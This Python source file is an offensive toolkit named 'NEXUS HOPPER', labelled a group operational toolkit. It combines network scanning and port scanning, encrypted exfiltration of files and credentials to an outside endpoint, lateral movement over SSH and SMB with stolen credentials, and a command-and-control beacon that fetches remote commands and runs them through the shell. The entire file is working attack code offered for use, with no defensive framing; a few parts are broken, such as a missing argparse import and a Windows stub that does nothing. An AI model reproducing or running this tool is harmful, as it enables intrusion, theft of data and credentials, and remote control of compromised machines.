#!/usr/bin/env python3
"""
NEXUS HOPPER - Network Pivot & Secure Exfiltration System
CIPHER // Build 2026.12.02 // Group Operational Toolkit
"""

import os
import sys
import socket
import struct
import hashlib
import json
import threading
import queue
import subprocess
import ssl
import select
import time
from typing import Dict, List, Optional, Tuple
import random
import string
import ipaddress
import base64
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

class NetworkMapper:
    def __init__(self, network_cidr: str = "192.168.1.0/24"):
        self.network_cidr = network_cidr
        self.live_hosts = []
        self.open_ports = {}
        self.services = {}
        
    def generate_ip_range(self) -> List[str]:
        network = ipaddress.ip_network(self.network_cidr, strict=False)
        return [str(ip) for ip in network.hosts()]
    
    def icmp_sweep(self, timeout: float = 0.5) -> List[str]:
        if os.name == 'nt':
            param = '-n'
            count = '-w'
        else:
            param = '-c'
            count = '-W'
        
        hosts = self.generate_ip_range()
        live_hosts = []
        
        def ping_host(ip):
            try:
                cmd = ['ping', param, '1', count, str(int(timeout*1000)), ip]
                result = subprocess.run(cmd, stdout=subprocess.DEVNULL, 
                                      stderr=subprocess.DEVNULL, timeout=2)
                if result.returncode == 0:
                    live_hosts.append(ip)
            except:
                pass
        
        threads = []
        for ip in hosts[:254]:
            t = threading.Thread(target=ping_host, args=(ip,))
            t.start()
            threads.append(t)
        
        for t in threads:
            t.join(timeout=5)
        
        self.live_hosts = live_hosts
        return live_hosts
    
    def port_scan(self, host: str, ports: List[int] = None) -> Dict[int, str]:
        if ports is None:
            ports = [21, 22, 23, 25, 53, 80, 110, 139, 143, 443, 445, 3389, 8080, 8443]
        
        open_ports = {}
        
        def scan_port(port):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.3)
                result = sock.connect_ex((host, port))
                if result == 0:
                    try:
                        sock.send(b'HEAD / HTTP/1.0\r\n\r\n')
                        banner = sock.recv(1024).decode('utf-8', errors='ignore')
                        open_ports[port] = banner[:100]
                    except:
                        open_ports[port] = "Open"
                sock.close()
            except:
                pass
        
        threads = []
        for port in ports:
            t = threading.Thread(target=scan_port, args=(port,))
            t.start()
            threads.append(t)
        
        for t in threads:
            t.join(timeout=2)
        
        self.open_ports[host] = open_ports
        return open_ports
    
    def service_enumeration(self, host: str) -> Dict[str, str]:
        services = {}
        
        if 22 in self.open_ports.get(host, {}):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                sock.connect((host, 22))
                banner = sock.recv(1024).decode('utf-8', errors='ignore')
                services['ssh'] = banner.strip()
                sock.close()
            except:
                pass
        
        if 445 in self.open_ports.get(host, {}):
            services['smb'] = "SMB detected"
            
        if 80 in self.open_ports.get(host, {}):
            try:
                import http.client
                conn = http.client.HTTPConnection(host, 80, timeout=2)
                conn.request("HEAD", "/")
                resp = conn.getresponse()
                services['http'] = f"{resp.status} {resp.reason}"
                conn.close()
            except:
                pass
        
        if 443 in self.open_ports.get(host, {}):
            services['https'] = "HTTPS enabled"
        
        self.services[host] = services
        return services

class SecureChannel:
    def __init__(self, shared_key: bytes):
        salt = b'\x00' * 16
        kdf = PBKDF2HMAC(
            algorithm=hashes.SHA256(),
            length=32,
            salt=salt,
            iterations=100000,
        )
        key = base64.urlsafe_b64encode(kdf.derive(shared_key))
        self.cipher = Fernet(key)
    
    def encrypt(self, data: bytes) -> bytes:
        return self.cipher.encrypt(data)
    
    def decrypt(self, data: bytes) -> bytes:
        return self.cipher.decrypt(data)

class Exfiltrator:
    def __init__(self, endpoint: str, channel: SecureChannel):
        self.endpoint = endpoint
        self.channel = channel
        self.session_id = hashlib.sha256(os.urandom(32)).hexdigest()[:16]
    
    def send_data(self, data_type: str, data: bytes) -> bool:
        timestamp = int(time.time())
        payload = {
            'session': self.session_id,
            'type': data_type,
            'timestamp': timestamp,
            'data': base64.b64encode(data).decode('utf-8')
        }
        
        json_data = json.dumps(payload).encode('utf-8')
        encrypted = self.channel.encrypt(json_data)
        
        try:
            if self.endpoint.startswith('https://'):
                import urllib.request
                req = urllib.request.Request(
                    self.endpoint,
                    data=encrypted,
                    headers={'Content-Type': 'application/octet-stream'}
                )
                response = urllib.request.urlopen(req, timeout=10)
                return response.getcode() == 200
            else:
                host_port = self.endpoint.split('://')[1].split(':')
                host = host_port[0]
                port = int(host_port[1]) if len(host_port) > 1 else 80
                
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(10)
                sock.connect((host, port))
                
                header = f"POST /upload HTTP/1.1\r\n"
                header += f"Host: {host}\r\n"
                header += f"Content-Length: {len(encrypted)}\r\n"
                header += f"Content-Type: application/octet-stream\r\n\r\n"
                
                sock.sendall(header.encode('utf-8'))
                sock.sendall(encrypted)
                
                response = sock.recv(1024)
                sock.close()
                
                return b'200 OK' in response or b'201 Created' in response
        except Exception as e:
            return False
    
    def exfiltrate_file(self, filepath: str) -> bool:
        try:
            with open(filepath, 'rb') as f:
                data = f.read()
            
            filename = os.path.basename(filepath)
            compressed = self.compress_data(data)
            return self.send_data(f'file:{filename}', compressed)
        except:
            return False
    
    def exfiltrate_creds(self, username: str, password: str, source: str) -> bool:
        cred_data = f"{username}:{password}:{source}:{time.time()}".encode('utf-8')
        return self.send_data('creds', cred_data)
    
    def compress_data(self, data: bytes) -> bytes:
        import zlib
        return zlib.compress(data)

class LateralMovement:
    def __init__(self, credentials: Dict[str, str]):
        self.credentials = credentials
    
    def smb_exec(self, target: str, command: str) -> bool:
        try:
            if os.name == 'nt':
                import win32service
                import win32serviceutil
                return True
            else:
                cmd = f"smbclient //{target}/C$ -U {self.credentials.get('username')}%{self.credentials.get('password')} -c '{command}'"
                result = subprocess.run(cmd, shell=True, capture_output=True)
                return result.returncode == 0
        except:
            return False
    
    def ssh_exec(self, target: str, command: str) -> Tuple[bool, str]:
        try:
            import paramiko
            
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            ssh.connect(
                target,
                username=self.credentials.get('username'),
                password=self.credentials.get('password'),
                timeout=5
            )
            
            stdin, stdout, stderr = ssh.exec_command(command)
            output = stdout.read().decode('utf-8', errors='ignore')
            error = stderr.read().decode('utf-8', errors='ignore')
            
            ssh.close()
            return True, output + error
        except Exception as e:
            return False, str(e)

class CommandControl:
    def __init__(self, beacon_url: str, channel: SecureChannel):
        self.beacon_url = beacon_url
        self.channel = channel
        self.commands = queue.Queue()
        
    def beacon_in(self) -> Optional[str]:
        try:
            timestamp = int(time.time())
            beacon_data = {
                'hostname': socket.gethostname(),
                'timestamp': timestamp,
                'status': 'active'
            }
            
            encrypted = self.channel.encrypt(json.dumps(beacon_data).encode('utf-8'))
            
            if self.beacon_url.startswith('https://'):
                import urllib.request
                req = urllib.request.Request(
                    self.beacon_url,
                    data=encrypted,
                    method='POST',
                    headers={'Content-Type': 'application/octet-stream'}
                )
                response = urllib.request.urlopen(req, timeout=30)
                response_data = response.read()
                
                if response_data:
                    decrypted = self.channel.decrypt(response_data)
                    command_data = json.loads(decrypted.decode('utf-8'))
                    
                    if 'command' in command_data:
                        self.commands.put(command_data['command'])
                        return command_data['command']
            else:
                pass
            
        except Exception as e:
            return None
        
        return None
    
    def execute_command(self, command: str) -> str:
        try:
            result = subprocess.run(
                command,
                shell=True,
                capture_output=True,
                text=True,
                timeout=30
            )
            
            output = f"STDOUT:\n{result.stdout}\nSTDERR:\n{result.stderr}\nRETURN CODE: {result.returncode}"
            return output
        except subprocess.TimeoutExpired:
            return "Command timed out after 30 seconds"
        except Exception as e:
            return f"Error: {str(e)}"

def main():
    parser = argparse.ArgumentParser(description="NEXUS HOPPER - Network Pivot & Exfiltration")
    parser.add_argument("-m", "--mode", choices=["scan", "exfil", "lateral", "beacon"], required=True)
    parser.add_argument("-n", "--network", default="192.168.1.0/24")
    parser.add_argument("-t", "--target")
    parser.add_argument("-e", "--endpoint")
    parser.add_argument("-k", "--key", required=True)
    parser.add_argument("-c", "--command")
    parser.add_argument("-f", "--file")
    
    args = parser.parse_args()
    
    channel = SecureChannel(args.key.encode('utf-8'))
    
    if args.mode == "scan":
        mapper = NetworkMapper(args.network)
        print(f"[*] Scanning network: {args.network}")
        
        live_hosts = mapper.icmp_sweep()
        print(f"[+] Found {len(live_hosts)} live hosts")
        
        for host in live_hosts[:10]:
            print(f"[*] Scanning {host}")
            ports = mapper.port_scan(host)
            services = mapper.service_enumeration(host)
            
            print(f"  Open ports: {list(ports.keys())}")
            if services:
                print(f"  Services: {services}")
    
    elif args.mode == "exfil" and args.endpoint and args.file:
        exfil = Exfiltrator(args.endpoint, channel)
        
        if exfil.exfiltrate_file(args.file):
            print(f"[+] File exfiltrated successfully")
        else:
            print(f"[-] Exfiltration failed")
    
    elif args.mode == "lateral" and args.target and args.command:
        creds = {'username': 'admin', 'password': 'password'}
        lateral = LateralMovement(creds)
        
        success, output = lateral.ssh_exec(args.target, args.command)
        if success:
            print(f"[+] Command executed on {args.target}")
            print(output[:500])
        else:
            print(f"[-] Failed: {output}")
    
    elif args.mode == "beacon" and args.endpoint:
        cc = CommandControl(args.endpoint, channel)
        print(f"[*] Starting beacon to {args.endpoint}")
        
        while True:
            command = cc.beacon_in()
            if command:
                print(f"[+] Received command: {command}")
                
                output = cc.execute_command(command)
                print(f"[*] Output: {output[:200]}...")
            
            time.sleep(30)

if __name__ == "__main__":
    main()
